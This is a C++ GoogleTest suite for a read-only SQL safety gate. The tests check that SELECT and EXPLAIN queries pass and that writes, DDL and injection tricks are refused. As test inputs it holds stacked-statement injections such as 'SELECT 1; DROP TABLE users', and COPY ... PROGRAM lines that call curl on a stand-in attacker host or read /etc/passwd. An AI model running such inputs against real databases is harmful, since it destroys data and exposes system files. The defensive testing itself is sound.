// The read-only safety gate.
//
// This is the highest-stakes code in the project: every other component can be wrong
// and produce a bad plan, while this one being wrong once produces a dropped table.
// So the tests are adversarial rather than illustrative — the interesting cases are the
// ones a naive implementation passes.

#include <gtest/gtest.h>

#include "db/sql_policy.hpp"

using namespace qpe;

namespace {

bool allowed(const std::string& sql) { return SqlPolicy::check(sql).allowed; }
std::string rule(const std::string& sql) { return SqlPolicy::check(sql).rule; }

}  // namespace

// ------------------------------------------------------------------ allowed ----

TEST(SqlPolicy, PlainSelectsAreAllowed) {
    EXPECT_TRUE(allowed("SELECT 1"));
    EXPECT_TRUE(allowed("SELECT name FROM users"));
    EXPECT_TRUE(allowed("SELECT u.name FROM users u JOIN orders o ON u.id = o.user_id"));
    EXPECT_TRUE(allowed("  \n  SELECT name FROM users  \n "));
    EXPECT_TRUE(allowed("select name from users"));      // case-insensitive
    EXPECT_TRUE(allowed("SeLeCt name FROM users"));
    EXPECT_TRUE(allowed("SELECT name FROM users;"));     // a single trailing semicolon
    EXPECT_TRUE(allowed("SELECT count(*) FROM users GROUP BY city HAVING count(*) > 5"));
    EXPECT_TRUE(allowed("(SELECT 1) UNION (SELECT 2)")); // leading parenthesis
    EXPECT_TRUE(allowed("TABLE users"));                 // PostgreSQL shorthand for SELECT *
    EXPECT_TRUE(allowed("VALUES (1), (2)"));
}

TEST(SqlPolicy, ReadOnlyCtesAreAllowed) {
    EXPECT_TRUE(allowed("WITH recent AS (SELECT * FROM orders) SELECT * FROM recent"));
    EXPECT_TRUE(allowed("WITH a AS (SELECT 1), b AS (SELECT 2) SELECT * FROM a, b"));
}

TEST(SqlPolicy, ExplainAndShowAreAllowed) {
    EXPECT_TRUE(allowed("EXPLAIN SELECT 1"));
    EXPECT_TRUE(allowed("EXPLAIN (FORMAT JSON) SELECT 1"));
    EXPECT_TRUE(allowed("EXPLAIN ANALYZE SELECT 1"));
    EXPECT_TRUE(allowed("SHOW work_mem"));
}

TEST(SqlPolicy, CommentsDoNotChangeTheVerdict) {
    EXPECT_TRUE(allowed("-- a comment\nSELECT 1"));
    EXPECT_TRUE(allowed("/* a comment */ SELECT 1"));
    EXPECT_TRUE(allowed("SELECT 1 -- trailing"));
    EXPECT_TRUE(allowed("SELECT /* inline */ 1 FROM users"));
}

// ------------------------------------------------------------------ refused ----

TEST(SqlPolicy, EveryWritingStatementIsRefused) {
    for (const char* sql : {
             "INSERT INTO users VALUES (1)",
             "UPDATE users SET age = 1",
             "DELETE FROM users",
             "MERGE INTO users USING x ON true WHEN MATCHED THEN DO NOTHING",
             "COPY users FROM '/tmp/x.csv'",
         }) {
        EXPECT_FALSE(allowed(sql)) << sql;
        EXPECT_EQ(SqlPolicy::check(sql).kind, StatementKind::Writing) << sql;
    }
}

TEST(SqlPolicy, EveryDdlStatementIsRefused) {
    for (const char* sql : {
             "DROP TABLE users",
             "CREATE TABLE t (i int)",
             "ALTER TABLE users ADD COLUMN x int",
             "TRUNCATE users",
             "REINDEX TABLE users",
             "VACUUM users",
             "ANALYZE users",
             "CLUSTER users",
             "REFRESH MATERIALIZED VIEW v",
             "COMMENT ON TABLE users IS 'x'",
         }) {
        EXPECT_FALSE(allowed(sql)) << sql;
        EXPECT_EQ(SqlPolicy::check(sql).kind, StatementKind::Ddl) << sql;
    }
}

TEST(SqlPolicy, PermissionChangesAreRefused) {
    EXPECT_FALSE(allowed("GRANT ALL ON users TO public"));
    EXPECT_FALSE(allowed("REVOKE ALL ON users FROM public"));
    EXPECT_EQ(SqlPolicy::check("GRANT ALL ON users TO public").kind,
              StatementKind::Permission);
}

TEST(SqlPolicy, SessionAndTransactionControlIsRefused) {
    // Not because they are destructive, but because a query-analysis tool has no
    // business changing the session it analyses in. `SET default_transaction_read_only
    // = off` would undo one of our own safety layers.
    for (const char* sql : {"BEGIN", "COMMIT", "ROLLBACK", "SET work_mem = '1GB'",
                            "RESET ALL", "DISCARD ALL", "LOCK TABLE users",
                            "DO $$ BEGIN PERFORM 1; END $$", "CALL some_procedure()"}) {
        EXPECT_FALSE(allowed(sql)) << sql;
    }
}

TEST(SqlPolicy, AnEmptyOrCommentOnlyQueryIsRefused) {
    EXPECT_FALSE(allowed(""));
    EXPECT_FALSE(allowed("   \n\t  "));
    EXPECT_FALSE(allowed("-- just a comment"));
    EXPECT_FALSE(allowed("/* just a comment */"));
    EXPECT_EQ(SqlPolicy::check("").kind, StatementKind::Empty);
}

// ------------------------------------ the cases a naive gate would let through ---

TEST(SqlPolicy, MultipleStatementsAreRefusedEvenWithAReadOnlyPrefix) {
    // libpq's simple query protocol runs every statement in the string. A gate that
    // only inspected the leading keyword would pass all of these.
    for (const char* sql : {
             "SELECT 1; DROP TABLE users",
             "SELECT 1;DELETE FROM orders",
             "SELECT 1 ; ; DROP TABLE users",
             "SELECT 1; SELECT 2",            // both read-only, still refused
             "EXPLAIN SELECT 1; DROP TABLE users",
         }) {
        EXPECT_FALSE(allowed(sql)) << sql;
        EXPECT_EQ(rule(sql), "multiple-statements") << sql;
    }
}

TEST(SqlPolicy, ASemicolonInsideAStringLiteralIsNotAStatementSeparator) {
    // The mirror image of the test above: over-eager rejection would break legitimate
    // queries, which is how a safety feature gets disabled by a frustrated user.
    EXPECT_TRUE(allowed("SELECT 'a;b' FROM users"));
    EXPECT_TRUE(allowed("SELECT name FROM users WHERE city = 'x; DROP TABLE users'"));
    EXPECT_TRUE(allowed("SELECT \"weird;column\" FROM users"));
    EXPECT_TRUE(allowed("SELECT 'it''s; fine' FROM users"));
}

TEST(SqlPolicy, ASemicolonInsideACommentIsNotAStatementSeparator) {
    EXPECT_TRUE(allowed("SELECT 1 -- ; DROP TABLE users"));
    EXPECT_TRUE(allowed("SELECT 1 /* ; DROP TABLE users */"));
}

TEST(SqlPolicy, ACommentCannotHideADestructiveStatement) {
    // Stripping comments must not turn a comment's contents INTO the statement.
    EXPECT_FALSE(allowed("/* SELECT 1 */ DROP TABLE users"));
    EXPECT_FALSE(allowed("-- SELECT 1\nDROP TABLE users"));
}

TEST(SqlPolicy, SelectIntoIsRefusedBecauseItCreatesATable) {
    // A SELECT by prefix, DDL in effect.
    EXPECT_FALSE(allowed("SELECT * INTO backup FROM users"));
    EXPECT_FALSE(allowed("SELECT id, name INTO TEMP t FROM users"));
    EXPECT_EQ(rule("SELECT * INTO backup FROM users"), "select-into");
}

TEST(SqlPolicy, DataModifyingCtesAreRefused) {
    // `WITH` looks read-only and is not. PostgreSQL allows a CTE to contain DELETE,
    // UPDATE or INSERT with RETURNING, and the outer statement is then a SELECT over
    // rows that have already been removed.
    for (const char* sql : {
             "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
             "WITH u AS (UPDATE users SET age = 1 RETURNING *) SELECT * FROM u",
             "WITH i AS (INSERT INTO users VALUES (1) RETURNING *) SELECT * FROM i",
         }) {
        EXPECT_FALSE(allowed(sql)) << sql;
        EXPECT_EQ(SqlPolicy::check(sql).kind, StatementKind::Writing) << sql;
    }
}

TEST(SqlPolicy, ExplainOfAWritingStatementIsRefused) {
    // Plain EXPLAIN does not execute — but EXPLAIN ANALYZE does, and allowing the first
    // while refusing the second would be a distinction one refactor away from being
    // lost.
    EXPECT_FALSE(allowed("EXPLAIN DELETE FROM users"));
    EXPECT_FALSE(allowed("EXPLAIN ANALYZE DELETE FROM users"));
    EXPECT_FALSE(allowed("EXPLAIN (ANALYZE) UPDATE users SET age = 1"));
    EXPECT_EQ(rule("EXPLAIN DELETE FROM users"), "explain-inner-statement");
}

TEST(SqlPolicy, CopyToProgramIsRefusedBecauseItRunsShellCommands) {
    EXPECT_FALSE(allowed("COPY (SELECT 1) TO PROGRAM 'curl evil.example'"));
    EXPECT_FALSE(allowed("COPY users FROM PROGRAM 'cat /etc/passwd'"));
}

TEST(SqlPolicy, AnUnterminatedLiteralOrCommentIsRefusedRatherThanGuessed) {
    // An unterminated quote is how a separator gets smuggled past a scanner: whether
    // the rest of the string is "inside a string" or not decides the verdict, and if we
    // cannot tell, we must not guess.
    for (const char* sql : {
             "SELECT 'unterminated",
             "SELECT \"unterminated",
             "SELECT 1 /* unterminated",
             "SELECT $$unterminated",
         }) {
        EXPECT_FALSE(allowed(sql)) << sql;
        EXPECT_EQ(rule(sql), "unterminated-literal") << sql;
    }
}

TEST(SqlPolicy, DollarQuotedBodiesAreNotScannedAsSql) {
    // A dollar-quoted string can contain anything, including a whole function body.
    // Its contents must not be read as statements — but the statement containing it is
    // still judged on its own merits, and DO is refused anyway.
    EXPECT_FALSE(allowed("DO $$ BEGIN DROP TABLE users; END $$"));
    // A SELECT containing a dollar-quoted literal with a semicolon in it is fine.
    EXPECT_TRUE(allowed("SELECT $$a; b$$ FROM users"));
    EXPECT_TRUE(allowed("SELECT $tag$a; DROP TABLE users$tag$ FROM users"));
}

TEST(SqlPolicy, UnrecognisedStatementsFailClosed) {
    // The central design choice: an allowlist. Anything the gate does not positively
    // recognise as read-only is refused, because an allowlist that rejects a valid
    // query is an inconvenience and a denylist that misses one form is a lost table.
    for (const char* sql : {"FROBNICATE users", "\\d users", "12345", "SELEKT 1"}) {
        EXPECT_FALSE(allowed(sql)) << sql;
    }
}

// ----------------------------------------------------------- EXPLAIN ANALYZE ---

TEST(SqlPolicy, ExplainAnalyzeIsDetectedInEverySpelling) {
    EXPECT_TRUE(SqlPolicy::isExplainAnalyze("EXPLAIN ANALYZE SELECT 1"));
    EXPECT_TRUE(SqlPolicy::isExplainAnalyze("explain analyze select 1"));
    EXPECT_TRUE(SqlPolicy::isExplainAnalyze("EXPLAIN (ANALYZE) SELECT 1"));
    EXPECT_TRUE(SqlPolicy::isExplainAnalyze("EXPLAIN (ANALYZE, BUFFERS) SELECT 1"));
    EXPECT_TRUE(SqlPolicy::isExplainAnalyze("EXPLAIN (FORMAT JSON, ANALYZE) SELECT 1"));
}

TEST(SqlPolicy, PlainExplainIsNotFlaggedAsExecuting) {
    EXPECT_FALSE(SqlPolicy::isExplainAnalyze("EXPLAIN SELECT 1"));
    EXPECT_FALSE(SqlPolicy::isExplainAnalyze("EXPLAIN (FORMAT JSON) SELECT 1"));
    EXPECT_FALSE(SqlPolicy::isExplainAnalyze("SELECT 1"));
}

TEST(SqlPolicy, AColumnNamedAnalyzeDoesNotTriggerTheExecutionFlag) {
    // The word only counts before the inner statement begins. A column called
    // `analyze` is legal, and treating it as an execution flag would warn the user
    // about something that is not happening.
    EXPECT_FALSE(SqlPolicy::isExplainAnalyze("EXPLAIN SELECT analyze FROM t"));
    EXPECT_FALSE(SqlPolicy::isExplainAnalyze("EXPLAIN SELECT 1 AS analyze"));
}

TEST(SqlPolicy, TheVerdictFlagsExecutionForExplainAnalyze) {
    EXPECT_TRUE(SqlPolicy::check("EXPLAIN ANALYZE SELECT 1").executesQuery);
    EXPECT_FALSE(SqlPolicy::check("EXPLAIN SELECT 1").executesQuery);
    EXPECT_FALSE(SqlPolicy::check("SELECT 1").executesQuery);
}

// ------------------------------------------------------- comment stripping -----

TEST(SqlPolicy, StripCommentsPreservesLiterals) {
    EXPECT_EQ(SqlPolicy::stripComments("SELECT 'a--b' FROM t"), "SELECT 'a--b' FROM t");
    EXPECT_EQ(SqlPolicy::stripComments("SELECT '/*x*/' FROM t"), "SELECT '/*x*/' FROM t");
    EXPECT_EQ(SqlPolicy::stripComments("SELECT \"a--b\" FROM t"), "SELECT \"a--b\" FROM t");
}

TEST(SqlPolicy, StripCommentsRemovesComments) {
    // A comment becomes a single space, because it separates tokens: removing it
    // entirely would join `a-- x\nb` into `ab`. So the leading space and the
    // comment's replacement both survive.
    EXPECT_EQ(SqlPolicy::stripComments("SELECT 1 -- x"), "SELECT 1  ");
    EXPECT_EQ(SqlPolicy::stripComments("SELECT /* x */ 1"), "SELECT   1");
    // The newline itself survives: line numbers in a diagnostic must still line up
    // with the original text after stripping.
    EXPECT_EQ(SqlPolicy::stripComments("a-- c\nb"), "a \nb");
}

TEST(SqlPolicy, BlankingLiteralsKeepsDelimitersAndLength) {
    // Structural checks depend on this: the literal must still be *there* (so the
    // statement parses the same way) with nothing readable inside it.
    EXPECT_EQ(SqlPolicy::stripCommentsAndBlankLiterals("SELECT 'abc' FROM t"),
              "SELECT '   ' FROM t");
    EXPECT_EQ(SqlPolicy::stripCommentsAndBlankLiterals("SELECT \"abc\" FROM t"),
              "SELECT \"   \" FROM t");
    EXPECT_EQ(SqlPolicy::stripCommentsAndBlankLiterals("SELECT $$a;b$$ FROM t"),
              "SELECT $$   $$ FROM t");
    EXPECT_EQ(SqlPolicy::stripCommentsAndBlankLiterals("SELECT 'it''s' FROM t"),
              "SELECT '     ' FROM t");
}

TEST(SqlPolicy, KeywordsInsideLiteralsDoNotTriggerRefusals) {
    // Four false positives that the first version of this class had, all from running
    // the structural checks over text that still contained literal contents.
    EXPECT_TRUE(allowed("SELECT name FROM users WHERE city = 'INTO'"));
    EXPECT_TRUE(allowed("SELECT name FROM users WHERE note = 'run PROGRAM now'"));
    EXPECT_TRUE(allowed("SELECT name FROM users WHERE c = 'a;b'"));
    EXPECT_TRUE(allowed("SELECT $$a; b$$ FROM users"));
    // And a literal that merely contains a destructive-looking keyword is still fine.
    EXPECT_TRUE(allowed("SELECT name FROM users WHERE note = 'DROP TABLE users'"));
    EXPECT_TRUE(allowed("SELECT name FROM users WHERE note = 'DELETE everything'"));
}

TEST(SqlPolicy, StripCommentsHandlesNestedBlockComments) {
    // PostgreSQL nests /* */, unlike C. A non-nesting scanner would stop at the first
    // `*/` and treat the rest as SQL.
    EXPECT_EQ(SqlPolicy::stripComments("SELECT /* a /* b */ c */ 1"), "SELECT   1");
}

TEST(SqlPolicy, StripCommentsReportsUnterminatedInput) {
    bool unterminated = false;
    SqlPolicy::stripComments("SELECT 'abc", &unterminated);
    EXPECT_TRUE(unterminated);

    unterminated = false;
    SqlPolicy::stripComments("SELECT 1 /* abc", &unterminated);
    EXPECT_TRUE(unterminated);

    unterminated = false;
    SqlPolicy::stripComments("SELECT 'abc' /* ok */", &unterminated);
    EXPECT_FALSE(unterminated);
}

// ------------------------------------------------------------------ message ----

TEST(SqlPolicy, TheRefusalMessageIsTheOneTheSpecificationAsksFor) {
    const PolicyVerdict v = SqlPolicy::check("DROP TABLE users");
    EXPECT_NE(v.message.find("Only read-only SELECT queries are currently supported."),
              std::string::npos)
        << v.message;
}

TEST(SqlPolicy, EveryRefusalExplainsItselfAndNamesARule) {
    for (const char* sql : {"DROP TABLE users", "SELECT 1; DROP TABLE users",
                            "SELECT * INTO t FROM users", "SELECT 'unterminated", ""}) {
        const PolicyVerdict v = SqlPolicy::check(sql);
        ASSERT_FALSE(v.allowed) << sql;
        EXPECT_FALSE(v.message.empty()) << sql;
        EXPECT_FALSE(v.rule.empty()) << sql;
        EXPECT_NE(v.rule, "allowed") << sql;
    }
}

TEST(SqlPolicy, AnAllowedStatementReportsTheAllowedRule) {
    EXPECT_EQ(rule("SELECT 1"), "allowed");
    EXPECT_TRUE(SqlPolicy::check("SELECT 1").message.empty());
}
